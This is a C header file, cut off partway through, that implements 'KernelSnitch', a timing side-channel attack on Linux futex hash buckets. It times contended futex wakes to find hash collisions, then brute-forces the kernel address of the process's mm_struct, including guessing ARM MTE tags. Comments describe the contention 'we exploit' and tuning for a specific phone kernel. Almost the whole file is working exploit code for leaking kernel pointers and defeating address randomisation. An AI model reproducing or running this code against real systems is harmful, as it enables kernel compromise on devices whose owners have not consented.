#pragma once

#include "timeutils.h"
#include "utils.h"
#include "futex_hash.h"

#include <linux/futex.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <unistd.h>
#include <stdint.h>
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <pthread.h>
#include <limits.h>

#define FUTEX_SZ (64ULL<<30)
#define FUTEX_MMAP_SZ (1ULL<<30)
#ifndef PAGE_SIZE
#define PAGE_SIZE 4096
#endif
#ifndef KS_PAGE_SIZE
#define KS_PAGE_SIZE PAGE_SIZE
#endif
#ifndef APPENDED_FUTEXES
#define APPENDED_FUTEXES 4096
#endif
#define MULITPLE 4
#ifndef KERNELSNITCH_IDENTITY_START
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#endif
#ifndef KERNELSNITCH_IDENTITY_END
#define KERNELSNITCH_IDENTITY_END (KERNELSNITCH_IDENTITY_START + (64ULL<<30))
#endif
#define IDENTITY_START KERNELSNITCH_IDENTITY_START
#define IDENTITY_END   KERNELSNITCH_IDENTITY_END
#define COARSE_SZ (1ULL << 30)

#ifndef KERNELSNITCH_BASELINE_SAMPLES
#define KERNELSNITCH_BASELINE_SAMPLES 2
#endif
#ifndef KERNELSNITCH_BASELINE_QUANTILE
#define KERNELSNITCH_BASELINE_QUANTILE 0
#endif
#if KERNELSNITCH_BASELINE_SAMPLES < 1 || \
    KERNELSNITCH_BASELINE_QUANTILE >= KERNELSNITCH_BASELINE_SAMPLES
#error "invalid KernelSnitch baseline profile"
#endif

#ifdef KERNELSNITCH_IDENTITY_WINDOWS
struct kernelsnitch_identity_window {
    size_t start;
    size_t end;
};
#endif

enum kernelsnitch_state {
    KERNELSNITCH_NOT_INIT = 0,
    KERNELSNITCH_INIT,
    KERNELSNITCH_COLLISIONS_FOUND,
    KERNELSNITCH_COLLISIONS_NOT_FOUND,
    KERNELSNITCH_MM_FOUND,
    KERNELSNITCH_MM_NOT_FOUND,
    KERNELSNITCH_LAST,
};

struct kernelsnitch_shared_state {
    volatile size_t mm_struct_sz;
    volatile size_t mm_slab_order;
    volatile size_t verbose;

    size_t collisions;
    size_t thread_cnt;
    size_t cpu_cnt;
    size_t futex_hash_table_size;
    size_t total_futexes;
    size_t appended_futexes;
    size_t repeat_measurement;
    size_t average;

    volatile unsigned char *futexes;
    volatile unsigned char inc_futex[KS_PAGE_SIZE];

    volatile size_t *futex_addrs;
    volatile size_t *times;
    volatile size_t found;
    volatile size_t mm_struct;

    pthread_t *tids;
    pthread_t *increase_tids;
    size_t increase_count;
    size_t increase_id;
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
    size_t identity_start;
    size_t identity_end;
#endif
    size_t identity_diff;
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
    size_t min_object_index;
    size_t max_object_index;
    int exact_identity_partition;
#endif
    /* Diagnostic counters: slabs walked, mm-struct candidates probed, and
     * futex-hash collisions accepted before a match. */
    size_t diag_slabs;
    size_t diag_candidates;
    size_t diag_hits;

    enum kernelsnitch_state state;

    int mte_enabled;
};

#define WAIT() do { for (size_t i = 0; i < 2; ++i) sched_yield(); } while (0)

/**
 * FUTEX syscall
 */
static int __futex(unsigned int *uaddr, int futex_op, unsigned int val, const struct timespec *timeout, unsigned int *uaddr2, unsigned int val3)
{
    return syscall(SYS_futex, uaddr, futex_op, val, timeout, uaddr2, val3);
}

/**
 * Do a private futex wait to increase the hash bucket of futex_hash(ks->inc_futex[id], current->mm_struct)
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.id: identifier of the futex user-space address to be used for the increase
 */
struct inc_arg {
    struct kernelsnitch_shared_state *ks;
    size_t id;
};
static void *__do_increase(void *arg)
{
    struct inc_arg *inc_arg = (struct inc_arg *)arg;
    struct kernelsnitch_shared_state *ks = inc_arg->ks;
    size_t id = inc_arg->id;
#ifndef FUTEX_WAIT_BITSET_PRIVATE
#define FUTEX_WAIT_BITSET_PRIVATE (FUTEX_WAIT_BITSET | FUTEX_PRIVATE_FLAG)
#endif
#ifndef FUTEX_WAKE_BITSET_PRIVATE
#define FUTEX_WAKE_BITSET_PRIVATE (FUTEX_WAKE_BITSET | FUTEX_PRIVATE_FLAG)
#endif
    /* bitset=1 : a wake carrying any other bitset has to walk the entire chain
     * while holding the bucket spinlock - that is the contention we exploit */
    SYSCHK(__futex((unsigned int *)&ks->inc_futex[id], FUTEX_WAIT_BITSET_PRIVATE, 0, NULL, NULL, 1));
    free(inc_arg);
    return 0;
}

/**
 * Creates threads and put them to sleep to increase the chain of a hash bucket
 * @arg ks: shared KernelSnitch state
 * @arg id: identifier of the futex user-space address to be used for the increase
 * @arg amount: increase
 */
static void __increase(struct kernelsnitch_shared_state *ks, size_t id, size_t amount)
{
    ks->increase_tids = calloc(amount, sizeof(*ks->increase_tids));
    ASSERT_pr((ks->increase_tids != NULL), "failed to allocate futex waiter ids\n");
    ks->increase_count = amount;
    ks->increase_id = id;
    for (size_t i = 0; i < amount; ++i) {
        struct inc_arg *inc_arg = calloc(1, sizeof(struct inc_arg));
        inc_arg->id = id;
        inc_arg->ks = ks;
        SYSCHK(pthread_create(&ks->increase_tids[i], 0, __do_increase,
                              (void *)inc_arg));
    }
    WAIT();
}

static void __decrease(struct kernelsnitch_shared_state *ks)
{
    if (!ks->increase_tids)
        return;
    SYSCHK(__futex((unsigned int *)&ks->inc_futex[ks->increase_id],
                   FUTEX_WAKE_PRIVATE, INT_MAX, NULL, NULL, 0));
    for (size_t i = 0; i < ks->increase_count; ++i)
        SYSCHK(pthread_join(ks->increase_tids[i], NULL));
    free(ks->increase_tids);
    ks->increase_tids = NULL;
    ks->increase_count = 0;
}

/* --- contention oracle -------------------------------------------------
 * FUTEX_WAKE_PRIVATE(val=0) returns before walking the waiter chain, so a
 * bucket full of sleepers is not measurably slower than an empty one (verified
 * on the F956U kernel: candidates fall back to ~13 cycles once the sleepers are
 * woken).  Keep the target bucket's spinlock genuinely contended instead, then
 * any address that hashes into it must wait for that lock.
 */
static volatile int __spin_run;
#define SPIN_THREADS 2
struct spin_arg { struct kernelsnitch_shared_state *ks; int cpu; };
static void *__spin_worker(void *arg)
{
    struct spin_arg *sa = (struct spin_arg *)arg;
    struct kernelsnitch_shared_state *ks = sa->ks;
    int cpu = sa->cpu;
    free(sa);
    /* off the measuring core so the lock really is held while we time */
    if (cpu > 0) pin_to_core(cpu);
    while (__atomic_load_n(&__spin_run, __ATOMIC_RELAXED))
        syscall(SYS_futex, (unsigned int *)&ks->inc_futex[128],
                FUTEX_WAKE_BITSET_PRIVATE, 1, NULL, NULL, 2);
    return 0;
}
static void __spin_start(struct kernelsnitch_shared_state *ks, pthread_t *tids)
{
    __atomic_store_n(&__spin_run, 1, __ATOMIC_RELAXED);
    for (int i = 0; i < SPIN_THREADS; ++i) {
        struct spin_arg *sa = calloc(1, sizeof(*sa));
        sa->ks = ks; sa->cpu = (i % 7) + 1;
        SYSCHK(pthread_create(&tids[i], 0, __spin_worker, sa));
    }
}
static void __spin_stop(pthread_t *tids)
{
    __atomic_store_n(&__spin_run, 0, __ATOMIC_RELAXED);
    for (int i = 0; i < SPIN_THREADS; ++i)
        SYSCHK(pthread_join(tids[i], NULL));
}

/**
 * Simple compare
 */
#ifndef REPEAT_MEASUREMENT
#define REPEAT_MEASUREMENT 128
#endif
#ifndef AVERAGE
#define AVERAGE (1<<3)
#endif
static int __compare(const void *a, const void *b);

/**
 * Contention-aware variant of __measure(): counts how many of the N wakes had
 * to spin on the bucket lock (samples far above the local median).  A single
 * contended wake is a rare event (~100ns window vs ~us syscall), so the count
 * rather than the minimum carries the signal.
 */
static size_t __measure_slow(
    struct kernelsnitch_shared_state *ks, size_t futex_addr, size_t *med_out)
{
    size_t __times[REPEAT_MEASUREMENT];
    size_t n = ks->repeat_measurement;
    size_t t0, t1;
    if (n > REPEAT_MEASUREMENT) n = REPEAT_MEASUREMENT;
    for (size_t l = 0; l < n; ++l) {
        t0 = rdtsc_begin();
        SYSCHK(__futex((unsigned int *)futex_addr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0));
        t1 = rdtsc_end();
        __times[l] = t1 - t0;
    }
    qsort(__times, n, sizeof(size_t), __compare);
    size_t med = __times[n / 2];
    size_t lim = med * 3 + 30;
    size_t cnt = 0;
    for (size_t l = 0; l < n; ++l)
        if (__times[l] > lim) ++cnt;
    if (med_out) *med_out = med;
    return cnt;
}

static int __compare(const void *a, const void *b)
{
    return (*(size_t *)a - *(size_t *)b);
}

/**
 * Performs the non-destructive traversal of the hashbucket futex_hash(futex_addr, current->mm_struct)
 * @arg futex_addr: user-space address of the futex (required only to be a mapped memory)
 * @return averaged time of the futex wait operation
 */
static size_t __measure(
    struct kernelsnitch_shared_state *ks, size_t futex_addr)
{
    size_t t0;
    size_t t1;
    size_t time = 0;
    // do some simple signal processing and reject bad ones
    size_t __times[REPEAT_MEASUREMENT];
    for (size_t l = 0; l < ks->repeat_measurement; ++l) {
        sched_yield();
        t0 = rdtsc_begin();
        SYSCHK(__futex((unsigned int *)futex_addr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0));
        t1 = rdtsc_end();
        __times[l] = t1 - t0;
    }
    qsort(__times, ks->repeat_measurement, sizeof(size_t), __compare);
    for (size_t l = 0; l < ks->average; ++l)
        time += __times[l];
    time /= ks->average;
    return time;
}

/**
 * Performs the bruteforce leak in the range [start, end]
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.range: range of the bruteforce attempt
 */
struct range {
    size_t id;
    size_t start;
    size_t end;
};
struct mm_leak_arg {
    struct kernelsnitch_shared_state *ks;
    struct range range;
};
static void *__mm_leak(void *arg)
{
    struct mm_leak_arg *mm_leak_arg = (struct mm_leak_arg *)arg;
    struct kernelsnitch_shared_state *ks = mm_leak_arg->ks;
    struct range *range = &mm_leak_arg->range;
    if (ks->verbose) pr_info("[% 3zd] start finding mm_struct [%016zx-%016zx]\n", range->id, range->start, range->end);
    size_t mm_slab_sz = KS_PAGE_SIZE << ks->mm_slab_order;
    for (size_t coarse_addr = range->start; (coarse_addr < range->end) && !ks->found; coarse_addr += COARSE_SZ) {
        if ((coarse_addr % (1ULL << 40)) == 0)
            if (ks->verbose) pr_info("[% 3zd] [%016zx-%016llx]\n", range->id, coarse_addr, coarse_addr + (1ULL << 40));
        size_t coarse_end = coarse_addr + COARSE_SZ;
#ifdef KERNELSNITCH_IDENTITY_WINDOWS
        if (coarse_end > range->end)
            coarse_end = range->end;
#endif
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
        if (ks->exact_identity_partition && coarse_end > range->end)
            coarse_end = range->end;
        for (size_t slab_addr = coarse_addr; (slab_addr < coarse_end) && !ks->found; slab_addr += mm_slab_sz) {
            ks->diag_slabs++;
            size_t first_candidate =
                slab_addr + ks->min_object_index * ks->mm_struct_sz;
            size_t candidate_end =
                slab_addr + (ks->max_object_index + 1) * ks->mm_struct_sz;
            if (candidate_end > slab_addr + mm_slab_sz)
                candidate_end = slab_addr + mm_slab_sz;
            for (size_t mm_struct_candidate = first_candidate; (mm_struct_candidate < candidate_end) && !ks->found; mm_struct_candidate += ks->mm_struct_sz) {
                ks->diag_candidates++;
#else
        for (size_t slab_addr = coarse_addr; (slab_addr < coarse_end) && !ks->found; slab_addr += mm_slab_sz) {
            ks->diag_slabs++;
            for (size_t mm_struct_candidate = slab_addr; (mm_struct_candidate < slab_addr + mm_slab_sz) && !ks->found; mm_struct_candidate += ks->mm_struct_sz) {
                ks->diag_candidates++;
#endif

                size_t found_hash = 1;
                if (!ks->mte_enabled) {
                    // test the mm_struct candidate
                    for (size_t i = 1; i < ks->collisions && found_hash; ++i)
                        found_hash = (futex_hash(ks->futex_addrs[0], mm_struct_candidate) == futex_hash(ks->futex_addrs[i], mm_struct_candidate));
                    if (found_hash) {
                        ks->diag_hits++;
                        ks->mm_struct = mm_struct_candidate;
                        ks->found = 1;
                        break;
                    }
                } else {
                    // need to set the tag if mte is enabled
                    for (size_t tag_candidate = 0;
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
                         tag_candidate < 16 && !ks->found;
#else
                         tag_candidate < 15 && !ks->found;
#endif
                         ++tag_candidate) {
                        size_t __mm_struct_candidate = mm_struct_candidate & ~(0xfULL << 56);
                        __mm_struct_candidate |= (tag_candidate << 56);
                        found_hash = 1;
                        for (size_t i = 1; i < ks->collisions && found_hash; ++i)
                            found_hash = (futex_hash(ks->futex_addrs[0], __mm_struct_candidate) == futex_hash(ks->futex_addrs[i], __mm_struct_candidate));
                        if (found_hash) {
                            ks->diag_hits++;
                            if (ks->verbose)
                                pr_info("found mm_struct %016zx\n", __mm_struct_candidate);
                            ks->mm_struct = __mm_struct_candidate;
                            ks->found = 1;
                            break;
                        }
                    }
                }
            }
        }
    }
    free(mm_leak_arg);
    return 0;
}

/****************************************************************************************************************/
/* EXTERNAL FUNCTIONS                                                                                           */
/****************************************************************************************************************/

/**
 * Setup phase of KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @arg __mm_slab_order: the order of the mm_struct slab
 * @arg __thread_cnt: thread count used for the bruteforcing phase
 * @arg __collision_cnt: collision count to then try to correlate the mm_struct address to the user addresses
 * @arg __verbose: amount of print info (1...enabled; 0...disabled)
 * @arg __mte_enabled: is mte enabled on the victim system (1...enabled; 0...disabled)
 * @return shared KernelSnitch state
 */
struct kernelsnitch_shared_state *kernelsnitch_setup(size_t __mm_struct_sz, size_t __mm_slab_order, size_t __thread_cnt, size_t __collision_cnt, size_t __verbose, size_t __mte_enabled)
{
    struct kernelsnitch_shared_state *ks = SYSCHK(mmap(0, sizeof(struct kernelsnitch_shared_state), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->mm_struct = -1;
    ks->mm_struct_sz = __mm_struct_sz;
    ks->mm_slab_order = __mm_slab_order;
    ks->cpu_cnt = sysconf(_SC_NPROCESSORS_ONLN)*2;
    ks->thread_cnt = __thread_cnt;
    ks->collisions = __collision_cnt;
    ks->verbose = __verbose;
    ks->mte_enabled = __mte_enabled;
    ks->appended_futexes = APPENDED_FUTEXES;
    ks->repeat_measurement = REPEAT_MEASUREMENT;
    ks->average = AVERAGE;

    // unfortunately I have to use a the kernelsnitch_shared_state and mmap(shared) as find collisions and bruteforce might be in different processes!!!
    ks->futex_hash_table_size = 256*ks->cpu_cnt;
    ks->total_futexes = ks->futex_hash_table_size*ks->collisions*MULITPLE;
    ks->times = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*ks->total_futexes, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->tids = (pthread_t *)SYSCHK(mmap(0, sizeof(pthread_t)*ks->thread_cnt, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->futexes = SYSCHK(mmap(0, FUTEX_SZ, PROT_NONE, MAP_ANON|MAP_PRIVATE|MAP_NORESERVE, -1, 0));
    for (size_t addr = 0; addr < FUTEX_SZ; addr += FUTEX_MMAP_SZ)
        SYSCHK(mmap((void *)((size_t)ks->futexes + addr), FUTEX_MMAP_SZ, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED|MAP_FIXED, -1, 0));
#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
    ks->identity_start = IDENTITY_START;
    ks->identity_end = IDENTITY_END;
    ks->identity_diff =
        (ks->identity_end - ks->identity_start) / ks->thread_cnt;
    ks->min_object_index = 0;
    ks->max_object_index =
        ((KS_PAGE_SIZE << ks->mm_slab_order) / ks->mm_struct_sz) - 1;
    ks->exact_identity_partition = 0;
#else
    ks->identity_diff = ((IDENTITY_END - IDENTITY_START)/ks->thread_cnt);
#endif

    ks->futex_addrs = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*(ks->collisions + 1), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));

    if (ks->verbose) pr_info("parameters cpu (%zd) mm_struct sz (%zx) mm slab order (%zd) thread cnt (%zd) collisions (%zd) mte %s\n",
        ks->cpu_cnt,
        ks->mm_struct_sz,
        ks->mm_slab_order,
        ks->thread_cnt,
        ks->collisions,
        ks->mte_enabled ? "enabled" : "disabled");
    pin_to_core(0);
    futex_init();

    ks->state = KERNELSNITCH_INIT;
    return ks;
}

void kernelsnitch_set_profile(
    struct kernelsnitch_shared_state *ks, size_t appended_futexes,
    size_t repeat_measurement, size_t average)
{
    ASSERT_pr((appended_futexes > 0), "invalid appended futex count\n");
    ASSERT_pr((repeat_measurement > 0 &&
               repeat_measurement <= REPEAT_MEASUREMENT),
              "invalid measurement count\n");
    ASSERT_pr((average > 0 && average <= repeat_measurement),
              "invalid measurement average\n");
    ks->appended_futexes = appended_futexes;
    ks->repeat_measurement = repeat_measurement;
    ks->average = average;
}

#if defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
void kernelsnitch_set_search_bounds(
    struct kernelsnitch_shared_state *ks, size_t identity_start,
    size_t identity_end, size_t min_object_index, size_t max_object_index,
    int exact_identity_partition)
{
    size_t objects_per_slab =
        (KS_PAGE_SIZE << ks->mm_slab_order) / ks->mm_struct_sz;
    ASSERT_pr((identity_start < identity_end),
              "invalid KernelSnitch identity bounds\n");
    ASSERT_pr((min_object_index < objects_per_slab),
              "invalid KernelSnitch minimum object index\n");
    ASSERT_pr((min_object_index <= max_object_index &&
               max_object_index < objects_per_slab),
              "invalid KernelSnitch maximum object index\n");
    ks->identity_start = identity_start;
    ks->identity_end = identity_end;
    ks->identity_diff =
        (ks->identity_end - ks->identity_start) / ks->thread_cnt;
    ks->min_object_index = min_object_index;
    ks->max_object_index = max_object_index;
    ks->exact_identity_partition = exact_identity_partition;
}
#endif

/**
 * Find collisions for different user space futex addresses within one process and the piled-up hash bucket
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_find_collisions(struct kernelsnitch_shared_state *ks)
{
    #define ID 128
#ifndef KERNELSNITCH_THRESHOLD_MULT
#define KERNELSNITCH_THRESHOLD_MULT 10
#endif
#ifndef KERNELSNITCH_COLLISION_CONFIRMATIONS
#define KERNELSNITCH_COLLISION_CONFIRMATIONS 3
#endif
    size_t count = 0;
    int __spin_mode = getenv("KSNITCH_SPIN_ORACLE") != NULL;
    int __ctrl_mode = getenv("KSNITCH_ORACLE_CONTROL") != NULL;
    long __scan_limit = getenv("KSNITCH_SCAN_LIMIT") ? atol(getenv("KSNITCH_SCAN_LIMIT")) : 0;
    size_t spin_thr = 6;
    size_t spin_max = 0;
    size_t wanted;
    size_t futex_addr;
    size_t id;
    ASSERT_pr((ks->state == KERNELSNITCH_INIT), "wrong state\n");
    ASSERT_pr((ks->collisions >= 2), "need at least one collision\n");
    wanted = ks->collisions - 1;

#ifndef KERNELSNITCH_BASELINE_SAMPLES
#define KERNELSNITCH_BASELINE_SAMPLES 8
#endif
#ifndef KERNELSNITCH_BASELINE_QUANTILE
#define KERNELSNITCH_BASELINE_QUANTILE 0
#endif
#if KERNELSNITCH_BASELINE_SAMPLES < 1 || \
    KERNELSNITCH_BASELINE_QUANTILE >= KERNELSNITCH_BASELINE_SAMPLES
#error "invalid KernelSnitch baseline profile"
#endif
    size_t approx_samples[KERNELSNITCH_BASELINE_SAMPLES];
    for (size_t i = 0; i < KERNELSNITCH_BASELINE_SAMPLES; ++i)
        approx_samples[i] = MIN(
            __measure(ks, (size_t)&ks->futexes[0]),
            __measure(ks, (size_t)&ks->futexes[KS_PAGE_SIZE+8]));
    qsort(approx_samples, KERNELSNITCH_BASELINE_SAMPLES,
          sizeof(approx_samples[0]), __compare);
    size_t approx_time = approx_samples[KERNELSNITCH_BASELINE_QUANTILE];

    // piled-up hash bucket ID 128
    // here, I append 4096 futexes to this hash bucket creating a distinction between most other empty or lightly populated ones
    /* spin oracle keeps the lock hot without 4096 sleepers */
    pthread_t __spin_tid[SPIN_THREADS];
    if (__spin_mode) {
        if (!__ctrl_mode) {
            __increase(ks, ID, ks->appended_futexes);
            usleep(100000);
            __spin_start(ks, __spin_tid);
            usleep(50000);
        }
        /* calibration: the contended address itself must be visibly slower */
        size_t __mh, __mr;
        size_t __cal_hot = __measure_slow(ks, (size_t)&ks->inc_futex[128], &__mh);
        size_t __cal_ref = __measure_slow(ks, (size_t)&ks->futexes[0], &__mr);
        /* the bucket lock is held for a whole chain walk (~usec), so the median
         * of a colliding address jumps ~8x; use the median as the score */
        spin_thr = __mr * 2 + 10;
        pr_info("[ksnitch] spin ctrl=%d cal hot=%zu(med=%zu) ref=%zu(med=%zu) gate=%zu approx=%zu threads=%d\n",
                __ctrl_mode, __cal_hot, __mh, __cal_ref, __mr, spin_thr, approx_time, SPIN_THREADS);
    } else {
        __increase(ks, ID, ks->appended_futexes);
    }
    if (ks->verbose) pr_info("start finding collisisons\n");

    // find futex user space address which collide with the piled-up hash bucket ID 128
    ks->futex_addrs[0] = (size_t)&ks->inc_futex[ID];
    if (ks->verbose) pr_info("target    %016zx\n", ks->futex_addrs[0]);
    size_t __i_limit = ks->total_futexes;
    if (__scan_limit > 0 && (size_t)__scan_limit < __i_limit)
        __i_limit = (size_t)__scan_limit;
    for (size_t i = 2; i < __i_limit && count < wanted; ++i) {
        id = (i * KS_PAGE_SIZE); /* diag: page-aligned so our hash == kernel hash */
        if (id >= FUTEX_SZ)
            break;
        futex_addr = (size_t)&ks->futexes[id];
        /* first touch on a fresh page costs a fault (~us) and looks exactly
         * like a piled-up bucket, so make the page present before timing */
        *(volatile unsigned int *)futex_addr = 0;
        if (__spin_mode) {
            size_t med;
            __measure_slow(ks, futex_addr, &med);
            ks->times[i] = med;
            if (med > spin_max) spin_max = med;
            if (med >= spin_thr && med >= 5000) {
                int ok = 1;
                for (size_t c = 1; c < 3; ++c) {
                    size_t m2;
                    __measure_slow(ks, futex_addr, &m2);
                    if (m2 < spin_thr) { ok = 0; break; }
                }
                if (ok) {
                    count++;
                    ks->futex_addrs[count] = futex_addr;
                    pr_info("[ksnitch] spin cand %016zx med=%zu\n", futex_addr, med);
                }
            }
            continue;
        }
        ks->times[i] = __measure(ks, futex_addr);
        if (ks->times[i] > (approx_time*KERNELSNITCH_THRESHOLD_MULT)) {
            int confirmed = 1;
            for (size_t confirmation = 1;
                 confirmation < KERNELSNITCH_COLLISION_CONFIRMATIONS;
                 ++confirmation) {
                if (__measure(ks, futex_addr) <=
                    (approx_time*KERNELSNITCH_THRESHOLD_MULT)) {
                    confirmed = 0;
                    break;
                }
            }
            if (!confirmed)
                continue;
            count++;
            ks->futex_addrs[count] = futex_addr;
            if (ks->verbose) pr_info("  %016zx\n", futex_addr);
        }
    }
#ifndef KERNELSNITCH_FALLBACK_MULT
#define KERNELSNITCH_FALLBACK_MULT 4
#endif
#if KERNELSNITCH_FALLBACK_MULT > 0
    if (wanted != count) {
        /* Second chance over the cached timing profile.  On this device the
         * uncontended floor is ~21 cycles, real collisions land at ~360 and
         * the plain MULT=10 gate is simply too coarse: a single noisy baseline
         * sample (68) pushes the gate above every real collision.  Reuse the
         * already-measured times[] instead of paying another full 4096*128
         * pass, and gate at a lower multiple with the same 3 confirmations. */
        size_t fallback = approx_time * KERNELSNITCH_FALLBACK_MULT;
        for (size_t i = 2; i < ks->total_futexes && count < wanted; ++i) {
            size_t id2 = (i * KS_PAGE_SIZE) | (i * 8 % KS_PAGE_SIZE);
            if (id2 >= FUTEX_SZ)
                break;
            if (ks->times[i] <= fallback)
                continue;
            int already = 0;
            for (size_t j = 1; j <= count; ++j) {
                if (ks->futex_addrs[j] == (size_t)&ks->futexes[id2]) {
                    already = 1;
                    break;
                }
            }
            if (already)
                continue;
            size_t futex_addr2 = (size_t)&ks->futexes[id2];
            int confirmed2 = 1;
            for (size_t c = 0; c < KERNELSNITCH_COLLISION_CONFIRMATIONS; ++c) {
                if (__measure(ks, futex_addr2) <= fallback) {
                    confirmed2 = 0;
                    break;
                }
            }
            if (!confirmed2)
                continue;
            count++;
            ks->futex_addrs[count] = futex_addr2;
        }
        if (count == wanted)
            pr_info("ksnitch fallback recovered collisions=%zd gate=%zd\n",
                    count, fallback);
    }
#endif
    if (__spin_mode) {
        size_t stat_slow = 0, stat_n = 0, i2;
        for (i2 = 2; i2 < ks->total_futexes; ++i2) {
            if (!ks->times[i2] && i2 >= ks->total_futexes) continue;
            ++stat_n;
            if (ks->times[i2] >= spin_thr) ++stat_slow;
        }
        pr_info("[ksnitch] spin scan n=%zu slow=%zu maxmed=%zu gate=%zu found=%zu/%zu\n",
                stat_n, stat_slow, spin_max, spin_thr, count, wanted);
        {
            size_t h38 = 0, h100 = 0, h1k = 0, h10k = 0;
            for (i2 = 2; i2 < ks->total_futexes; ++i2) {
                size_t v = ks->times[i2];
                if (v >= 38) ++h38;
                if (v >= 100) ++h100;
                if (v >= 1000) ++h1k;
                if (v >= 10000) ++h10k;
            }
            pr_info("[ksnitch] med hist ge38=%zu ge100=%zu ge1k=%zu ge10k=%zu\n",
                    h38, h100, h1k, h10k);
        }
        /* top hits, whether or not they passed the gate */
        for (size_t r = 0; r < 6; ++r) {
            size_t best = 0, best_i = 0;
            for (i2 = 2; i2 < ks->total_futexes; ++i2) {
                size_t c2 = ks->times[i2];
                if (c2 > best) { best = c2; best_i = i2; }
            }
            if (!best_i) break;
            pr_info("[ksnitch] top med=%zu at %016zx\n", best,
                    (size_t)&ks->futexes[best_i * KS_PAGE_SIZE]);
            ks->times[best_i] = 0;
        }
    }
    {
        size_t stat_slow = 0, stat_n = 0, i2;
        for (i2 = 2; i2 < ks->total_futexes; ++i2) {
            if (!ks->times[i2]) continue;
            ++stat_n;
            if (ks->times[i2] > approx_time * KERNELSNITCH_THRESHOLD_MULT) ++stat_slow;
        }
        pr_info("[ksnitch] scan approx=%zu mult=%d scanned=%zu slow=%zu gate=%zu\n",
                approx_time, (int)KERNELSNITCH_THRESHOLD_MULT, stat_n, stat_slow,
                approx_time * KERNELSNITCH_THRESHOLD_MULT);
    }
    if (wanted == count) {
        if (ks->verbose) pr_info("found %zd collisisons\n", count);
        ks->state = KERNELSNITCH_COLLISIONS_FOUND;
    } else {
        pr_warning("only found %zd collisions -> cannot continue\n", count);
        if (getenv("KSNITCH_TIMING_DIAG")) {
            size_t min_t = (size_t)-1, max_t = 0, sum_t = 0, n_t = 0;
            for (size_t i = 2; i < ks->total_futexes; ++i) {
                id = (i * KS_PAGE_SIZE) | (i * 8 % KS_PAGE_SIZE);
                if (id >= FUTEX_SZ) break;
                if (ks->times[i] == 0) continue;
                if (ks->times[i] < min_t) min_t = ks->times[i];
                if (ks->times[i] > max_t) max_t = ks->times[i];
                sum_t += ks->times[i];
                n_t++;
            }
            pr_warning("ksnitch timing diag approx_time=%zu threshold=%zu "
                       "min=%zu max=%zu mean=%zu n=%zu\n",
                       approx_time, approx_time * KERNELSNITCH_THRESHOLD_MULT,
                       min_t, max_t, n_t ? sum_t / n_t : 0, n_t);
        }
        ks->state = KERNELSNITCH_COLLISIONS_NOT_FOUND;
    }
    {
        size_t k3, n3 = count + 1;
        size_t on[40], off[40];
        if (n3 > 40) n3 = 40;
        for (k3 = 0; k3 < n3; ++k3)
            on[k3] = __measure(ks, ks->futex_addrs[k3]);
        if (__spin_mode) {
            if (!__ctrl_mode)
            __spin_stop(__spin_tid);
            __decrease(ks);
        } else {
            __decrease(ks);
        }
        for (k3 = 0; k3 < n3; ++k3) {
            off[k3] = __measure(ks, ks->futex_addrs[k3]);
            pr_info("[ksnitch] cand addr=%016zx on=%zu off=%zu\n",
                    (size_t)ks->futex_addrs[k3], on[k3], off[k3]);
        }
        return;
    }
    __decrease(ks);
}
size_t kernelsnitch_found_collisions(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND || ks->state == KERNELSNITCH_COLLISIONS_NOT_FOUND), "wrong state\n");
    return ks->state == KERNELSNITCH_COLLISIONS_FOUND;
}

/**
 * Brute-forcing phase, where it tests all mm_struct candidates and matches the hash collisions for this current candidate with the observed user space futex addresses
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_bruteforce(struct kernelsnitch_shared_state *ks)
{
#ifdef KERNELSNITCH_IDENTITY_WINDOWS
    static const struct kernelsnitch_identity_window windows[] =
        KERNELSNITCH_IDENTITY_WINDOWS;
    const size_t window_count = sizeof(windows) / sizeof(windows[0]);
#endif
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND), "wrong state\n");
    if (ks->verbose) pr_info("start bruteforcing\n");
    reset_cpu_pin();

    for (size_t i = 0; i < ks->thread_cnt; ++i) {
        struct mm_leak_arg *mm_leak_arg = (struct mm_leak_arg *)SYSCHK(calloc(1, sizeof(struct mm_leak_arg)));
        mm_leak_arg->ks = ks;
        mm_leak_arg->range.id = i;
#ifdef KERNELSNITCH_IDENTITY_WINDOWS
        size_t window_id = i % window_count;
        size_t part_id = i / window_count;
        size_t part_count =
            (ks->thread_cnt + window_count - 1) / window_count;
        size_t span = windows[window_id].end - windows[window_id].start;
        size_t slab_size = KS_PAGE_SIZE << ks->mm_slab_order;
        mm_leak_arg->range.start = windows[window_id].start +
            span * part_id / part_count;
        mm_leak_arg->range.end = windows[window_id].start +
            span * (part_id + 1) / part_count;
        mm_leak_arg->range.start =
            (mm_leak_arg->range.start + slab_size - 1) & ~(slab_size - 1);
        mm_leak_arg->range.end &= ~(slab_size - 1);
#elif defined(APP_REQUIRE_FRESH_P0_SESSION) && APP_REQUIRE_FRESH_P0_SESSION
